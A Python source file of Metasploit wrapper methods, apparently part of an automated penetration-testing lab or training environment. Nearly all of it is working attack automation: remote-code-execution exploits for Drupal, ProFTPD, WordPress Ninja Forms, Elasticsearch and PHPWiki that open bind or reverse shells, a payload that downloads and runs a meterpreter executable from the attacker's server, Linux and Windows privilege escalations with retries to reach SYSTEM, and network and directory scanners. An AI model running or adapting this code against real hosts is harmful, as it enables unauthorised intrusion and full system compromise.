"""Metasploit module wrappers for :class:`MsfClient`.

One method per supported Metasploit module (exploits, privilege escalations,
post modules and scanners). They are kept apart from the RPC/session plumbing in
``msf_client`` and mixed into :class:`MsfClient`, which provides the core methods
and ``logger`` the stubs below declare for the type checker.
"""

import re
import time

from collections.abc import Callable, Iterator
from contextlib import contextmanager
from typing import TYPE_CHECKING, Any


def _group1(match: "re.Match[str] | None") -> str:
    assert match is not None
    return match.group(1)


class MsfModuleMixin:
    if TYPE_CHECKING:
        import logging

        logger: logging.Logger
        lhost: str
        client: Any

        def run_module(self, module_type: str, module_name: str, module_params: dict[str, Any], payload_name: str | None = None, payload_params: dict[str, Any] | None = None, forced_params: dict[str, Any] | None = None, run_with_console: bool = True, verbose: bool = False) -> Any: ...
        def get_session_id(self, result: str, rhost: str) -> str | None: ...
        def get_sessions(self) -> Any: ...
        def run_shell_command(self, session_id: Any, cmd: str, os: str = "linux") -> str: ...
        def run_msf_command(self, cmd: str) -> str: ...

    def exploit_drupal_coder_exec(self, rhost: str) -> str | None:
        result = self.run_module(
                        module_type = 'exploit',
                        module_name = 'unix/webapp/drupal_coder_exec',
                        module_params = {'RHOSTS': rhost, 'TARGETURI': '/drupal'},
                        payload_name = 'cmd/unix/bind_netcat',
                        payload_params = {'LPORT': 8181},
                )

        return self.get_session_id(result, rhost)

    def exploit_proftpd_modcopy_exec(self, rhost: str) -> str | None:
        result = self.run_module(
                        module_type = 'exploit',
                        module_name = 'unix/ftp/proftpd_modcopy_exec',
                        module_params = {'RHOSTS': rhost, 'SITEPATH': '/var/www/uploads/', 'TARGETURI': '/uploads/'},
                        payload_name = 'cmd/unix/bind_perl',
                        payload_params = {'LPORT': 8181},
                )

        return self.get_session_id(result, rhost)

    def exploit_wp_ninja_forms_unauthenticated_file_upload(self, rhost: str) -> str | None:
        # The Ninja Forms unauthenticated upload yields PHP execution as the WAMP
        # service account (NT AUTHORITY\LOCAL SERVICE); php/download_exec then pulls
        # a Windows meterpreter exe (bind_tcp, LPORT 4444) onto the target and runs
        # it. The exe is served by the attacker over HTTP (attacker/bootstrap.sh)
        # because the lab has no internet, so the payload cannot come from a public
        # URL. The exe was generated with
        # `msfvenom -p windows/meterpreter/bind_tcp LPORT=4444 -f exe`.
        # Run without a console: the console's options_str includes all default
        # runoptions (~50 set commands), and MSF's console drops the payload line
        # buried at the end, falling back to php/meterpreter/reverse_tcp.  The RPC
        # execute() path passes the payload correctly.
        self.run_module(
                module_type = 'exploit',
                module_name = 'multi/http/wp_ninja_forms_unauthenticated_file_upload',
                module_params = {'RHOSTS': rhost, 'TARGETURI': '/wordpress/', 'FORM_PATH': 'index.php/king-of-hearts/', 'RPORT': '80', 'AllowNoCleanup': True},
                payload_name = 'php/download_exec',
                payload_params = {'URL': f'http://{self.lhost}:8000/windows_bind_meterpreter_4444.exe'},
                run_with_console = False,
        )

        time.sleep(15)
        return self._run_bind_handler(rhost, 'windows/meterpreter/bind_tcp', 4444)

    def _wait_for_new_session(
        self,
        sessions_before: set[str],
        *,
        match: Callable[[dict[str, Any]], bool] | None = None,
        confirm: Callable[[str], bool] | None = None,
        attempts: int = 18,
        delay: int = 5,
    ) -> tuple[str | None, str | None]:
        """Poll ``session.list`` for a session that opened after ``sessions_before``.

        The Metasploit RPC API exposes no push or subscription for sessions
        (``session.list`` is the only enumeration method and takes no change
        cursor), so a session that arrives asynchronously at a background handler
        can only be noticed by diffing the list on a timer. This is the shared
        "fake callback" the reverse/handler-based exploits build on.

        ``match`` filters the newly-seen sessions by their info dict (e.g. by host);
        ``confirm`` is the authoritative per-session check (e.g. a ``whoami``). The
        newest candidate that passes ``confirm`` is returned as the first element;
        the newest ``match`` is returned as the second (a fallback for when the host
        fields are blank right after an escalation but ``confirm`` never succeeds).
        With no ``confirm`` the newest match is itself the confirmed result. Returns
        ``(confirmed, fallback)`` and stops as soon as a confirmed session is found.
        """
        fallback: str | None = None
        for _ in range(attempts):
            time.sleep(delay)
            # One snapshot per poll: reading get_sessions() repeatedly while
            # filtering races a session closing mid-poll, which turned a dict
            # index into a KeyError and crashed the caller.
            sessions = self.get_sessions()
            new_ids = set(sessions.keys()) - sessions_before
            if match is not None:
                matched = [s for s in new_ids if match(sessions.get(s, {}))]
            else:
                matched = list(new_ids)
            if confirm is None:
                if matched:
                    newest = str(sorted(matched, key=int)[-1])
                    return newest, newest
                continue
            # Prefer a host match, but probe every new session: the host fields can
            # be blank right after a successful escalation, so confirm() decides.
            if matched:
                fallback = str(sorted(matched, key=int)[-1])
            pool = matched or sorted(new_ids, key=int)
            for cand in sorted(pool, key=int, reverse=True):
                if confirm(cand):
                    return str(cand), fallback
        return None, fallback

    @contextmanager
    def _handler_jobs_cleanup(self) -> Iterator[None]:
        """Stop any Metasploit jobs created within the ``with`` block on exit.

        Reverse/bind handlers run as background jobs (configured explicitly on
        ``multi/handler`` or spun up by a local exploit module). Diffing
        ``jobs.list`` around the block and stopping only the jobs it added keeps
        handlers from accumulating across episodes, without touching unrelated jobs
        such as the payload-serving HTTP job or another host's handler. Stopping a
        handler job tears down its listener but leaves the sessions it already
        opened intact.
        """
        jobs_before = set(self.client.jobs.list.keys())
        try:
            yield
        finally:
            for jid in set(self.client.jobs.list.keys()) - jobs_before:
                try:
                    self.client.jobs.stop(jid)
                except Exception:
                    self.logger.debug('failed to stop handler job %s', jid, exc_info=True)

    def _run_bind_handler(self, rhost: str, payload_name: str, lport: int, retries: int = 18, delay: int = 5) -> str | None:
        """Attach a bind handler as a background job and return the new session id.

        multi/handler run on the shared console falls back to the framework's
        default payload, so the bind payload is configured on a job instead and we
        poll the session list for the session it opens on ``rhost``.
        """
        sessions_before = set(self.get_sessions().keys())
        with self._handler_jobs_cleanup():
            handler = self.client.modules.use('exploit', 'multi/handler')
            payload = self.client.modules.use('payload', payload_name)
            payload['RHOST'] = rhost
            payload['LPORT'] = lport
            handler.execute(payload=payload)

            confirmed, _ = self._wait_for_new_session(
                sessions_before,
                match=lambda s: s.get('session_host') == rhost or s.get('target_host') == rhost,
                attempts=retries,
                delay=delay,
            )
            return confirmed


    def exploit_elasticsearch_script_mvel_rce(self, rhost: str) -> str | None:
        result = self.run_module(
                module_type = 'exploit',
                module_name = 'multi/elasticsearch/script_mvel_rce',
                module_params = {'RHOSTS': rhost},
                payload_name = 'java/meterpreter/bind_tcp',
                payload_params = {'LPORT': 4444},
                forced_params =  {'LHOST': None}
        )

        return self.get_session_id(result, rhost)

    def exploit_phpwiki_ploticus_exec(self, rhost: str) -> str | None:
        result = self.run_module(
                        module_type = 'exploit',
                        module_name = 'multi/http/phpwiki_ploticus_exec',
                        module_params = {'RHOSTS': rhost, 'TARGETURI': '/phpwiki/'},
                        payload_name = 'generic/shell_bind_tcp',
                        payload_params = {'LPORT': 8181, 'encoder': 'php/base64'}
                )

        return self.get_session_id(result, rhost)

    def privesc_overlayfs_priv_esc(self, rhost: str, session_id: Any) -> str | None:
        result = self.run_module(
                        module_type = 'exploit',
                        module_name = 'linux/local/overlayfs_priv_esc',
                        module_params = {'SESSION': session_id, 'target': 0}, # TODO: target maybe needs to be a property
                        payload_name = 'linux/x86/shell/bind_tcp',
                        payload_params = {'RHOST': rhost, 'LPORT': 8181},
                )

        return self.get_session_id(result, rhost)

    def privesc_exim_deliver_message(self, rhost: str, session_id: Any) -> str | None:
        if self.get_sessions().get(str(session_id), {}).get('type') != 'meterpreter':
            session_id = self.post_shell_to_meterpreter(session_id)
            if session_id is None:
                return None
        result = self.run_module(
                        module_type = 'exploit',
                        module_name = 'linux/local/exim4_deliver_message_priv_esc',
                        module_params = {'SESSION': int(session_id)},
                        payload_name = 'linux/x64/meterpreter/reverse_tcp',
                        payload_params = {'LHOST': self.lhost, 'LPORT': 4433, 'PrependSetuid': True},
                )

        return self.get_session_id(result, rhost)

    def _session_is_system(self, session_id: Any) -> bool:
        # Confirm a candidate session is really SYSTEM, independent of the
        # session_host/target_host fields (which MsfClient notes are populated
        # unreliably right after a privilege escalation). `whoami` on the new
        # session reports `nt authority\system` when the escalation worked.
        try:
            whoami = self.run_shell_command(session_id, 'whoami', os='windows')
        except Exception as exc:
            self.logger.debug('pe_windscribe: whoami on session %s failed: %s', session_id, exc)
            return False
        return 'nt authority\\system' in whoami.lower()

    def privesc_windscribe(self, rhost: str, session_id: Any) -> str | None:
        # CVE-2018-11479: the Windscribe VPN client's WindscribeService runs as
        # LocalSystem and exposes a named pipe (\\.\pipe\WindscribeService) that
        # launches an attacker-supplied program without validating it, so any local
        # user can run code as SYSTEM. It affects Windscribe before 1.82 (validated
        # on 1.81.44); the host is exploitable purely because this outdated client
        # is installed, not because of any misconfiguration. The module is x86-only,
        # so it takes an x86 meterpreter payload, and it predates the
        # AutoCheck/ForceExploit mixin, so SESSION is the only option it accepts.
        #
        # The named-pipe trigger is flaky: a single run lands a session only about
        # half the time (the service does not always launch the payload), so fire
        # it up to four times. Each attempt uses its own LPORT (8182-8185) and its
        # reverse handler is left running until the whole routine ends, so a
        # callback that arrives after an attempt's poll window still reaches a live
        # listener instead of the closed port of a torn-down handler.

        # The SYSTEM session lands on the same machine as the session we escalate
        # from, so also match against that host: the post-privesc host fields are
        # unreliable, and this gives a second thing to match on.
        before_sessions = self.get_sessions()
        parent_host = before_sessions.get(str(session_id), {}).get('session_host')
        target_hosts = {host for host in (rhost, parent_host) if host}
        sessions_before = set(before_sessions.keys())

        def on_target_host(info: dict[str, Any]) -> bool:
            return (info.get('session_host') in target_hosts
                    or info.get('target_host') in target_hosts)

        confirmed: str | None = None
        fallback: str | None = None
        # Keep every attempt's reverse handler alive until the whole routine ends
        # -- a callback arriving after an attempt's poll window still finds a live
        # listener -- then stop only the jobs this routine created.
        with self._handler_jobs_cleanup():
            for attempt in range(4):
                lport = 8182 + attempt
                output = self.run_module(
                                module_type = 'exploit',
                                module_name = 'windows/local/windscribe_windscribeservice_priv_esc',
                                module_params = {'SESSION': session_id},
                                payload_name = 'windows/meterpreter/reverse_tcp',
                                payload_params = {'LHOST': self.lhost, 'LPORT': lport},
                        )
                if output:
                    for line in output.splitlines():
                        lowered = line.lower()
                        if ('no session was created' in lowered
                                or 'exploit aborted' in lowered
                                or 'not be exploited' in lowered):
                            self.logger.info('pe_windscribe (attempt %d/4): %s', attempt + 1, line.strip())

                confirmed, attempt_fallback = self._wait_for_new_session(
                    sessions_before,
                    match=on_target_host,
                    confirm=self._session_is_system,
                    attempts=20,
                    delay=3,
                )
                fallback = attempt_fallback or fallback
                if confirmed:
                    break
                self.logger.info('pe_windscribe produced no confirmed SYSTEM session (attempt %d/4); retrying', attempt + 1)

        if confirmed:
            return confirmed
        if fallback is not None:
            # A new session appeared on the target but whoami never confirmed
            # SYSTEM (e.g. the command channel was unresponsive); hand it back
            # rather than discard a probably-successful escalation.
            self.logger.warning('pe_windscribe: returning session %s without SYSTEM confirmation', fallback)
            return fallback
        return None

    def post_shell_to_meterpreter(self, session_id: Any, payload: str | None = None, lport: int = 4455, platform: str = 'linux') -> str | None:
        rhost = self.get_sessions()[str(session_id)]['target_host']
        sessions_before = set(self.get_sessions().keys())
        is_bind = payload is not None and 'bind' in payload

        params: dict[str, Any] = {'SESSION': session_id, 'LPORT': lport, 'HANDLER': not is_bind}
        if payload is not None:
            params['PAYLOAD_OVERRIDE'] = payload
            params['PLATFORM_OVERRIDE'] = platform
        if not is_bind:
            params['LHOST'] = self.lhost

        with self._handler_jobs_cleanup():
            self.run_module(
                            module_type = 'post',
                            module_name = 'multi/manage/shell_to_meterpreter',
                            module_params = params,
                    )
            if is_bind:
                result = self.run_module(
                                module_type = 'exploit',
                                module_name = 'multi/handler',
                                module_params = {},
                                payload_name = payload,
                                payload_params = {'RHOST': rhost, 'LPORT': lport},
                        )
                confirmed = self.get_session_id(result, rhost)
                if confirmed is not None:
                    return confirmed

            confirmed, _ = self._wait_for_new_session(
                sessions_before,
                match=lambda s: s.get('type') == 'meterpreter'
                        and (s.get('session_host') == rhost or s.get('target_host') == rhost),
                attempts=18,
                delay=5,
            )
            return confirmed

    def scan_portscan(self, rhosts: str, ports: str, threads: int = 10) -> list[str]:
        result = self.run_module(
                        module_type = 'auxiliary',
                        module_name = 'scanner/portscan/tcp',
                        module_params = {'RHOSTS': rhosts, 'PORTS': ports, 'THREADS': threads},
                )

        result = [line for line in result.split('\n') if 'TCP OPEN' in line]
        result = [_group1(re.match(r".*- ([\.\d:]+) - .*", x)) for x in result]

        self.logger.info(f"Scan result: {result}")

        return result

    def scan_dir_scanner(self, rhosts: str, port: str, threads: int = 1) -> list[str]:
        result = self.run_module(
                module_type = 'auxiliary',
                module_name = 'scanner/http/dir_scanner',
                module_params = {'RHOSTS': rhosts, 'RPORT': port, 'THREADS': threads, 'DICTIONARY': '/vagrant/http_dir.txt'},
                run_with_console = True
        )
        result = [line for line in result.split('\n')
                  if '[+] Found' in line and re.search(r' (200|301|302|403) ', line)]
        print(result)
        result = [_group1(re.match(r".*https?://.+/(.+)/ [0-9]+ .*", x)) for x in result]

        self.logger.info(f"Folders found on the Http service: {result}")
        return result

    def scan_ping_sweep(self, rhosts: str, session_id: Any) -> list[str]:
        result = self.run_module(
                        module_type = 'post',
                        module_name = 'multi/gather/ping_sweep',
                        module_params = {'RHOSTS': rhosts, 'SESSION': session_id}
                )

        result = [line for line in result.split('\n') if 'host found' in line]
        result = [_group1(re.match(r".*\t([\.\d]+) .*", x)) for x in result]

        self.logger.info(f"Scan result: {result}")
        return result

    def scan_os_smb(self, rhost: str) -> list[str | None]:
        result = self.run_module(
                        module_type = 'auxiliary',
                        module_name = 'scanner/smb/smb_version',
                        module_params = {'RHOSTS': rhost},
                        run_with_console = True
        )
        nresult = []
        for line in result.split('\n'):
            if 'Host is running' in line:
                nresult.append('linux' if 'Samba' in line else 'windows' if 'Windows' in line else None)
            elif 'Host could not be identified:' in line:
                nresult.append('linux' if 'Samba' in line else 'windows' if re.search(r"Windows.*Windows", line) is not None else None)

        self.logger.info(f"Scan result: {nresult}")
        return nresult

    def get_os_by_cmd(self, session_id: Any) -> str | None:
        if "Linux" in self.run_shell_command(session_id, "uname"):
            return "linux"

        if "Windows" in self.run_shell_command(session_id, "cmd /c ver", os='windows'): # doesn't work before windows 2000
            return "windows"

        if "Linux" in self.run_shell_command(session_id, "cat /proc/version"):
            return "linux"

        self.logger.warning(f"Os detection failed for session {session_id}")
        return None

    def is_session_meterpreter(self, session_id: Any) -> bool:
        sessions = self.get_sessions()
        if session_id not in sessions:
            self.logger.warning(f"Impossible to check session type, session {session_id} not found")
            return False

        return bool(sessions[session_id]["type"] == 'meterpreter')
